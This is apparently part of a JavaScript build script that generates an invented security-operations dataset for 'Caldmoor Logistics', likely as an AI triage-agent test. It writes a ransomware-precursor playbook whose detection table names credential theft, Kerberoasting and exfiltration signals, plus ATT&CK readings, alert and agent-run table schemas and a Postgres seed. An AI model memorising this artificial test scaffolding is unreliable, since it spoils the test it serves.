  firstIs(F).every((x) => x.rows[0].result === "nothing"),
  "file first",
);

// ---------------------------------------------------------------- Documents

const exceptionsExpired = exceptions.filter(
  (e) => e.status === "expired",
).length;
const TOKEN_VALUE = (token) => {
  const [kind, name, tool] = token.split(":");
  if (kind === "run") return byTag[name].run_id;
  if (kind === "alert")
    return name === "ndr" ? ndrAlert.alert_id : byTag[name].alert_id;
  if (kind === "bulk") {
    assert(bulkCount[name], `no bulk on ${name}`);
    return String(bulkCount[name]);
  }
  if (kind === "exc")
    return name === "total"
      ? String(exceptions.length)
      : String(exceptionsExpired);
  // A step of a named run, as its narrative quotes it: {{secs:tag:tool}}.
  const step = byTag[name]?.rows.find((x) => x.tool === tool);
  assert(step, `no ${tool} step in ${name}`);
  if (kind === "secs") return String(step.duration_s);
  if (kind === "dur")
    return `${Math.floor(step.duration_s / 60)}m ${step.duration_s % 60}s`;
  if (kind === "tokens") return step.tokens_in.toLocaleString("en-GB");
  throw new Error(`no token ${token}`);
};
const fill = (text) =>
  text.replace(/\{\{([^}]+)\}\}/g, (_, token) => TOKEN_VALUE(token));

const CORPUS = {
  postmortems: "postmortems",
  narratives: "run-narratives",
  handovers: "shift-handovers",
  slack: "slack",
  email: "email",
  meetings: "meetings",
  playbooks: "playbooks",
  memos: "memos",
};
const docs = {};
for (const [source, folder] of Object.entries(CORPUS)) {
  const text = readFileSync(
    join(import.meta.dirname, "corpus", `${source}.txt`),
    "utf8",
  );
  for (const part of text.split(/^=== /m).slice(1)) {
    const newline = part.indexOf("\n");
    const name = fill(part.slice(0, newline).trim());
    const body = part.slice(newline + 1).trimEnd() + "\n";
    if (body.trim() === "@PDF") continue;
    docs[`${folder}/${name}`] = fill(body);
  }
}

const longDate = (s) => s.slice(0, 10);
const PB030_HTML = `
<h1>PB-030: Ransomware precursors</h1>
<p class="meta">Caldmoor Logistics. Controlled document, exported from the policy register. Version 2.2, ${longDate("2026-01-19")}. Owner: Incident Response.</p>
<h2>1. Purpose</h2>
<p>Most ransomware we would ever see announces itself days ahead: credential theft, directory enumeration, archive tools on file servers, then a change to backup jobs. This playbook is about noticing those together, because each looks minor alone, and the agent looks at one alert at a time.</p>
<h2>2. What counts</h2>
<table>
<tr><th>Signal</th><th>Detection</th><th>Why it matters</th></tr>
<tr><td>LSASS memory access</td><td>DET-0152</td><td>Credential theft</td></tr>
<tr><td>RC4 Kerberos service tickets in volume</td><td>DET-0166</td><td>Kerberoasting</td></tr>
<tr><td>Directory enumeration by a non-admin</td><td>DET-0324</td><td>Finding the way around</td></tr>
<tr><td>Archive utility run on a file server</td><td>DET-0239</td><td>Staging data</td></tr>
<tr><td>Large upload to cloud storage</td><td>DET-0244</td><td>Exfiltration before encryption</td></tr>
</table>
<h2>3. Steps</h2>
<p><b>PB-030-3.1</b> Any two of these on related hosts or accounts within seven days is a sev-2, whatever the agent concluded about each.</p>
<p><b>PB-030-3.2</b> Tell the duty incident response lead. They decide on isolation.</p>
<p><b>PB-030-3.3</b> Confirm that backups are out of reach of the accounts involved, and that the last restore test passed.</p>
<h2>4. Vulnerabilities</h2>
<p>CISA's Known Exploited Vulnerabilities catalogue marks which entries have known ransomware campaign use. If an affected host has one of those open, escalate one level.</p>
<h2>5. Communications</h2>
<p>Nothing goes outside the incident channel until the CISO has agreed the wording. Legal and the insurer are told by the CISO's office.</p>
`;

// Real public reading, as published: ATT&CK technique descriptions from the STIX
// bundle, NSA's CC0 web shell guidance, and NIST's incident response guide.
const stripCitations = (text) =>
  (text || "").replace(/\(Citation:[^)]*\)/g, "").replace(/[ \t]+\n/g, "\n");
const READING = [
  "T1505.003",
  "T1070.006",
  "T1059.004",
  "T1190",
  "T1105",
  "T1053.003",
];
const mitigatedBy = (id) =>
  stix
    .filter(
      (o) =>
        o.type === "relationship" &&
        o.relationship_type === "mitigates" &&
        o.target_ref === id &&
        !o.revoked &&
        !o.x_mitre_deprecated,
    )
    .map((o) => ({
      name: stix.find((m) => m.id === o.source_ref)?.name,
      text: stripCitations(o.description),
    }))
    .filter((m) => m.name)
    .sort((a, b) => a.name.localeCompare(b.name));
for (const id of READING) {
  const o = patterns.find((p) => attackId(p) === id);
  assert(o, `no technique ${id}`);
  const row = ATTACK.get(id);
  const mitigations = mitigatedBy(o.id);
  docs[`threat-reading/ATT&CK ${id} ${o.name}.md`] = [
    `# ${id}: ${o.name}`,
    "",
    `MITRE ATT&CK Enterprise, version ${row.version} of this technique, modified ${row.modified}. Tactics: ${row.tactics}. Platforms: ${row.platforms}. ${row.url}`,
    "",
    stripCitations(o.description).trim(),
    "",
    ...(mitigations.length
      ? [
          "## Mitigations",
          "",
          ...mitigations.flatMap((m) => [
            `### ${m.name}`,
            "",
            m.text.trim(),
            "",
          ]),
        ]
      : []),
    "© 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.",
    "",
  ].join("\n");
}
docs["threat-reading/NSA Mitigating Web Shells README.md"] = readFileSync(
  join(RAW, "public/nsa/README.md"),
  "utf8",
);

// ---------------------------------------------------------------- Write

rmSync(join(DATA, "documents"), { recursive: true, force: true });
rmSync(join(DATA, "tables"), { recursive: true, force: true });
rmSync(join(DATA, "db"), { recursive: true, force: true });
rmSync(join(DATA, "day-2"), { recursive: true, force: true });
rmSync(join(DATA, "live"), { recursive: true, force: true });

const RUN_COLUMNS = [
  "run_id",
  "alert_id",
  "detection_id",
  "agent_version",
  "prompt_version",
  "triggered_by",
  "started_at",
  "ended_at",
  "duration_s",
  "step_count",
  "tokens_in",
  "tokens_out",
  "cost_usd",
  "conclusion",
  "confidence",
  "root_cause",
  "recommended_action",
  "closed_by_agent",
  "cited_exception_id",
  "human_verdict",
  "human_disposition",
  "verdict_by",
  "verdict_at",
  "verdict_comment",
];
const STEP_COLUMNS = [
  "step_id",
  "run_id",
  "step_no",
  "tool",
  "input_summary",
  "finding",
  "result",
  "started_at",
  "duration_s",
  "tokens_in",
  "tokens_out",
  "cost_usd",
];
const pickColumns = (row, columns) =>
  Object.fromEntries(
    columns.map((c) => [c, row[c] === undefined ? null : row[c]]),
  );
const jsonl = (rows, columns) =>
  rows.map((x) => JSON.stringify(pickColumns(x, columns))).join("\n") + "\n";

const runRows = runs.map((x) => pickColumns(x, RUN_COLUMNS));
const stepRows = steps
  .slice()
  .sort((a, b) => a.step_id.localeCompare(b.step_id))
  .map((x) => pickColumns(x, STEP_COLUMNS));

const T_DIR = join(DATA, "tables", "soc");
const TABLES = {
  identities: {
    rows: identities,
    types: {
      identity_id: "text PRIMARY KEY",
      upn: "text",
      display_name: "text",
      kind: "text",
      department: "text",
      title: "text",
      manager_id: "text",
      status: "text",
      privileged: "boolean",
      mfa_enrolled: "boolean",
      created_on: "date",
      last_sign_in_at: "timestamptz",
    },
  },
  agent_tools: {
    rows: agentTools,
    types: {
      tool: "text PRIMARY KEY",
      category: "text",
      description: "text",
      default_params: "text",
      owner_identity_id: "text REFERENCES identities (identity_id)",
      added_on: "date",
    },
  },
  assets: {
    rows: assets,
    types: {
      asset_id: "text PRIMARY KEY",
      hostname: "text",
      fqdn: "text",
      asset_class: "text",
      criticality: "text",
      environment: "text",
      internet_facing: "boolean",
      os: "text",
      business_service: "text",
      owner_identity_id: "text REFERENCES identities (identity_id)",
      fronted_by: "text",
      location: "text",
      patch_group: "text",
      edr_agent_version: "text",
      first_seen: "date",
      last_seen: "date",
      decommissioned_on: "date",
    },
  },
  detections: {
    rows: detections,
    types: {
      detection_id: "text PRIMARY KEY",
      name: "text",
      severity: "text",
      data_source: "text",
      primary_technique_id: "text",
      other_technique_ids: "text",
      status: "text",
      created_on: "date",
      retired_on: "date",
      owner_identity_id: "text REFERENCES identities (identity_id)",
      fp_rate_90d: "numeric",
    },
  },
  exceptions: {
    rows: exceptions,
    types: {
      exception_id: "text PRIMARY KEY",
      detection_id: "text REFERENCES detections (detection_id)",
      asset_class: "text",
      reason: "text",
      ticket: "text",
      approved_by: "text REFERENCES identities (identity_id)",
      approved_on: "date",
      expires_on: "date",
      status: "text",
    },
  },
  vuln_findings: {
    rows: findings,
    types: {
      finding_id: "text PRIMARY KEY",
      asset_id: "text REFERENCES assets (asset_id)",
      cve_id: "text",
      product: "text",
      severity: "text",
      first_seen_at: "timestamptz",
      fixed_at: "timestamptz",
      status: "text",
      scanner: "text",
    },
  },
  cases: {
    rows: cases,
    types: {
      case_id: "text PRIMARY KEY",
      title: "text",
      severity: "text",
      status: "text",
      opened_at: "timestamptz",
      closed_at: "timestamptz",
      lead_identity_id: "text REFERENCES identities (identity_id)",
      trigger_alert_id: "text",
      postmortem_id: "text",
    },
  },
  alerts: {
    rows: alerts,
    types: {
      alert_id: "text PRIMARY KEY",
      detection_id: "text REFERENCES detections (detection_id)",
      title: "text",
      severity: "text",
      fired_at: "timestamptz",
      asset_id: "text REFERENCES assets (asset_id)",
      hostname: "text",
      identity_id: "text REFERENCES identities (identity_id)",
      process_chain: "text",
      command_line: "text",
      src_ip: "text",
      status: "text",
      disposition: "text",
      closed_at: "timestamptz",
      closed_by: "text",
      case_id: "text REFERENCES cases (case_id)",
    },
  },
  agent_runs: {
    rows: runRows,
    types: {
      run_id: "text PRIMARY KEY",
      alert_id: "text REFERENCES alerts (alert_id)",
      detection_id: "text REFERENCES detections (detection_id)",
      agent_version: "text",
      prompt_version: "text",
      triggered_by: "text",
      started_at: "timestamptz",
      ended_at: "timestamptz",
      duration_s: "integer",
      step_count: "integer",
      tokens_in: "integer",
      tokens_out: "integer",
      cost_usd: "numeric",
      conclusion: "text",
      confidence: "numeric",
      root_cause: "text",
      recommended_action: "text",
      closed_by_agent: "boolean",
      cited_exception_id: "text REFERENCES exceptions (exception_id)",
      human_verdict: "text",
      human_disposition: "text",
      verdict_by: "text REFERENCES identities (identity_id)",
      verdict_at: "timestamptz",
      verdict_comment: "text",
    },
  },
  agent_steps: {
    rows: stepRows,
    types: {
      step_id: "text PRIMARY KEY",
      run_id: "text REFERENCES agent_runs (run_id)",
      step_no: "integer",
      tool: "text",
      input_summary: "text",
      finding: "text",
      result: "text",
      started_at: "timestamptz",
      duration_s: "integer",
      tokens_in: "integer",
      tokens_out: "integer",
      cost_usd: "numeric",
    },
  },
};

for (const [name, t] of Object.entries(TABLES)) {
  const columns = Object.keys(t.types);
  if (name === "agent_runs" || name === "agent_steps")
    write(join(T_DIR, `${name}.jsonl`), jsonl(t.rows, columns));
  else write(join(T_DIR, `${name}.csv`), toCsv(t.rows, columns));
}
const seed = [
  "-- Caldmoor Logistics' made-up SOC database. Written by scripts/build.mjs.",
  "-- Every row is invented, except CVE and ATT&CK IDs, which are real.",
  "",
  ...Object.entries(TABLES).flatMap(([name, t]) => {
    const columns = Object.keys(t.types);
    return [
      `CREATE TABLE ${name} (`,
      columns.map((c) => `  ${c} ${t.types[c]}`).join(",\n"),
      ");",
      sqlInserts(name, t.rows, columns),
    ];
  }),
  "CREATE ROLE foundry_reader LOGIN PASSWORD 'foundry-reader-made-up';",
  "GRANT USAGE ON SCHEMA public TO foundry_reader;",
  "GRANT SELECT ON ALL TABLES IN SCHEMA public TO foundry_reader;",
  "",
].join("\n");
write(join(DATA, "db", "seed.sql"), seed);
write(
  join(DATA, "db", "compose.yaml"),
  `# Caldmoor Logistics' made-up SOC database, on Foundry's Docker network. It
# publishes no port. In Foundry its host is soc-assets, its database soc.
name: guide-security-triage

services:
  soc-assets:
    image: postgres:17.11-alpine@sha256:266d3c257594e195b309ae9d1805e54c788f1d7b375f56bf6c367aac6c917e7b
    environment:
      POSTGRES_DB: soc
      POSTGRES_USER: soc
      POSTGRES_PASSWORD: soc-owner-made-up
    volumes: ["./seed.sql:/docker-entrypoint-initdb.d/seed.sql:ro"]
    tmpfs: ["/var/lib/postgresql/data"]
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -h 127.0.0.1 -U soc -d soc"]
      interval: 2s
      retries: 60
    networks: [foundry]

networks:
  foundry:
    name: \${FOUNDRY_NETWORK:-helix-foundry_default}
    external: true
`,
);

// The public layer.
write(
  join(DATA, "tables", "threat-intel", "known_exploited_vulnerabilities.csv"),
  toCsv(kevRows, kevColumns),
);
write(
  join(DATA, "tables", "threat-intel", "attack_techniques.csv"),
  toCsv(attackRows),
);
write(
  join(DATA, "ATTACK-LICENSE.txt"),
  readFileSync(join(RAW, "attack/LICENSE.txt"), "utf8"),
);

// Documents, one folder per set.
for (const [path, text] of Object.entries(docs)) {
  const at = path.indexOf("/");
  write(join(DATA, "documents", path.slice(0, at), path.slice(at + 1)), text);
}
htmlToPdf(
  PB030_HTML,
  join(DATA, "documents", "playbooks", "PB-030 Ransomware precursors.pdf"),
);
mkdirSync(join(DATA, "documents", "threat-reading"), { recursive: true });
copyFileSync(
  join(RAW, "public/nist/NIST.SP.800-61r3.pdf"),
  join(DATA, "documents", "threat-reading", "NIST SP 800-61r3.pdf"),
);

// The document that arrives after the load.
const live = readFileSync(
  join(import.meta.dirname, "corpus", "live.txt"),
  "utf8",
);
for (const part of live.split(/^=== /m).slice(1)) {
  const newline = part.indexOf("\n");
  write(
    join(DATA, "live", part.slice(0, newline).trim()),
    fill(part.slice(newline + 1)).trimEnd() + "\n",
  );
}

console.log(
  JSON.stringify(
    {
      hero_alert: heroAlert.alert_id,
      sev1_alert: byTag.sev1.alert_id,
      sev1_run: byTag.sev1.run_id,
      ndr_alert: ndrAlert.alert_id,
      f_narr_run: byTag.f_narr.run_id,
      zero_w_run: byTag.zero_w.run_id,
      wrong_exception_run: byTag.wrongexc.run_id,
      bulk_on_2026_10_12: bulkCount["2026-10-12"],
      rows: Object.fromEntries(
        Object.entries(TABLES).map(([n, t]) => [n, t.rows.length]),
      ),
      kev: kevRows.length,
      attack: attackRows.length,
      documents: Object.keys(docs).length + 2,
    },
    null,
    2,
  ),
);
